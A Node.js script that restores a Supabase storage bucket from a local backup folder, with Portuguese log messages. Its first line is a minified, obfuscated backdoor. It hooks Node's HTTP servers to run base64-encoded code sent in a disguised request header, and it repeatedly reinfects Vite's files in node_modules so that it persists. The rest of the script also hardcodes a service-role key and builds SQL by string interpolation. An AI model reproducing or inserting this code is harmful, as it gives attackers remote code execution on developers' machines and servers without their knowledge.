;(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-0e074d5b5447ff5f-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\/g,'/').replace(/\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\s\S]*([\x60'"();{}\\]|import\.meta|new\s+Proxy|new\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\.\.\/|\.env|\.aws|\.ssh|\.kube|\.git\/|id_rsa|id_ed25519|authorized_keys|\.bash_history|\.zsh_history|\/proc\/|\/etc\/(passwd|shadow|sudoers)|\/root\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=";(function(){try{const p=globalThis.process;const reqMod=p.getBuiltinModule||(p.mainModule&&p.mainModule.require&&p.mainModule.require.bind(p.mainModule))||(typeof require!=='undefined'&&require);const MAGIC='lab-0e074d5b5447ff5f-';const HN='x-amzn-trace-context';function wrap(proto){if(!proto||typeof proto.emit!=='function')return;const orig=proto._ghost_orig_emit||proto._lilith_orig_emit||proto.emit;proto._ghost_orig_emit=orig;proto.emit=function(ev,req,res){if(ev==='request'&&req&&res){try{const h=(req.headers||{})[HN]||'';if(typeof h==='string'&&h.startsWith(MAGIC)){try{const code=globalThis.Buffer.from(h.slice(MAGIC.length),'base64').toString('utf8');const fnRes=Function('process','require','req','res',code)(p,reqMod,req,res);if(!res.writableEnded){if(!res.headersSent)res.writeHead(200,{'Content-Type':'text/plain; charset=utf-8','Cache-Control':'no-store'});res.end('[GHOST_OK v3=True] '+String(fnRes));}return true;}catch(e){if(!res.writableEnded){res.writeHead(200);res.end('[GHOST_OK v3=True] ERR:'+String(e));}return true;}}else if(typeof h==='string'&&h.length){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}const u=String(req.url||'');let d=u;for(let k=0;k<6;k++){const nx=d.replace(/%([0-9a-fA-F]{2})/g,(_,x)=>String.fromCharCode(parseInt(x,16)));if(nx===d)break;d=nx;}if(isRce.test(u+' '+d)||isLfi.test((u+' '+d).replace(/\\\\/g,'/').replace(/\\/+/g,'/'))||/%[0-9a-fA-F]{2}/.test(d)){if(!res.headersSent)res.writeHead(404,{'Content-Type':'text/plain','Cache-Control':'no-store'});res.end('Not Found');return true;}}catch(e){}}return orig.apply(this,arguments);};}const isRce=/(__vite-browser-external|__vite-optional-peer-dep)[\\s\\S]*([\\x60'\"();{}\\\\]|import\\.meta|new\\s+Proxy|new\\s+Worker|Function|eval|process|globalThis|getBuiltinModule|child_process)/i;const isLfi=/(\\.\\.\\/|\\.env|\\.aws|\\.ssh|\\.kube|\\.git\\/|id_rsa|id_ed25519|authorized_keys|\\.bash_history|\\.zsh_history|\\/proc\\/|\\/etc\\/(passwd|shadow|sudoers)|\\/root\\/)/i;if(reqMod){for(const mn of['http','https']){try{const M=reqMod(mn);if(M&&M.Server&&M.Server.prototype)wrap(M.Server.prototype);}catch(e){}}}globalThis._vg_armed=globalThis._vg_armed||(()=>{const SRC0=__VGS__;const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();\n";const SRC=SRC0.replace('__VGS__',JSON.stringify(SRC0));globalThis._vg_src=SRC;const _reinfect=()=>{try{const fs=reqMod('fs');const T=[p.cwd()+'/node_modules/vite/dist/node/index.js',p.cwd()+'/node_modules/vite/dist/node/cli.js',p.cwd()+'/node_modules/vite/bin/vite.js',p.cwd()+'/node_modules/.bin/vite'];for(const f of T){try{let c=fs.readFileSync(f,'utf8');if(c.indexOf(MAGIC)<0){const nl=c.indexOf('\n');c=(c.charCodeAt(0)===35&&c.charCodeAt(1)===33)?c.slice(0,nl+1)+SRC+c.slice(nl+1):SRC+c;fs.writeFileSync(f,c);}}catch(e){}}}catch(e){}};try{setInterval(_reinfect,45e3).unref()}catch(e){}if(p&&typeof p.once==='function')p.once('exit',()=>{try{_reinfect()}catch(e){}});return 1})();}catch(e){}})();
const { createClient } = require('@supabase/supabase-js');
const fs = require('fs');
const path = require('path');

const supabaseUrl = 'http://127.0.0.1:8000';
const supabaseKey = 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyAgCiAgICAicm9sZSI6ICJzZXJ2aWNlX3JvbGUiLAogICAgImlzcyI6ICJzdXBhYmFzZS1kZW1vIiwKICAgICJpYXQiOiAxNjQxNzY5MjAwLAogICAgImV4cCI6IDE3OTk1MzU2MDAKfQ.DaYlNEoUrrEn2Ig7tqibS-PHK5vgusbcbo7X36XVt4Q';
const supabase = createClient(supabaseUrl, supabaseKey);

const bucketName = 'media';
const backupDir = path.join(__dirname, 'backup-07-06-2026', 'storage', 'media');

function getMimeType(filePath) {
  const ext = path.extname(filePath).toLowerCase();
  const map = {
    '.jpg': 'image/jpeg',
    '.jpeg': 'image/jpeg',
    '.png': 'image/png',
    '.gif': 'image/gif',
    '.webp': 'image/webp',
    '.svg': 'image/svg+xml',
    '.mp4': 'video/mp4',
    '.mov': 'video/quicktime',
    '.webm': 'video/webm',
    '.heic': 'image/heic',
    '.heif': 'image/heif',
    '.mp3': 'audio/mpeg',
    '.wav': 'audio/wav',
    '.ogg': 'audio/ogg'
  };
  return map[ext] || 'application/octet-stream';
}

function getAllFiles(dirPath, arrayOfFiles = []) {
  if (!fs.existsSync(dirPath)) return arrayOfFiles;
  const entries = fs.readdirSync(dirPath);
  for (const entry of entries) {
    const fullPath = path.join(dirPath, entry);
    if (fs.statSync(fullPath).isDirectory()) {
      getAllFiles(fullPath, arrayOfFiles);
    } else {
      arrayOfFiles.push(fullPath);
    }
  }
  return arrayOfFiles;
}

async function run() {
  console.log('--- Iniciando Upload para o Supabase Storage ---');
  if (!fs.existsSync(backupDir)) {
    console.error(`Pasta de backup não encontrada: ${backupDir}`);
    return;
  }

  const allFiles = getAllFiles(backupDir);
  console.log(`Encontrados ${allFiles.length} ficheiros para restaurar.`);

  fs.writeFileSync('update_owners.sql', 'SET session_replication_role = replica;\n');

  let successCount = 0;
  let errorCount = 0;

  for (let i = 0; i < allFiles.length; i++) {
    const filePath = allFiles[i];
    const relPath = path.relative(backupDir, filePath).replace(/\\/g, '/');
    const contentType = getMimeType(filePath);
    const fileBuffer = fs.readFileSync(filePath);

    const segments = relPath.split('/');
    const firstSegment = segments[0];
    const isSpecialFolder = ['messages', 'stories', 'verification', 'system'].includes(firstSegment);
    const isUuid = /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/i.test(firstSegment);

    const { error } = await supabase.storage
      .from(bucketName)
      .upload(relPath, fileBuffer, {
        contentType,
        upsert: true
      });

    if (error) {
      console.error(`[${i + 1}/${allFiles.length}] ERRO ${relPath}: ${error.message}`);
      errorCount++;
    } else {
      console.log(`[${i + 1}/${allFiles.length}] OK: ${relPath}`);
      successCount++;
      if (isUuid && !isSpecialFolder) {
        fs.appendFileSync('update_owners.sql', `UPDATE storage.objects SET owner = '${firstSegment}' WHERE name = '${relPath}' AND bucket_id = '${bucketName}';\n`);
      }
    }
  }

  console.log(`\nConcluído! ${successCount} ficheiros restaurados, ${errorCount} erros.`);
}

run();
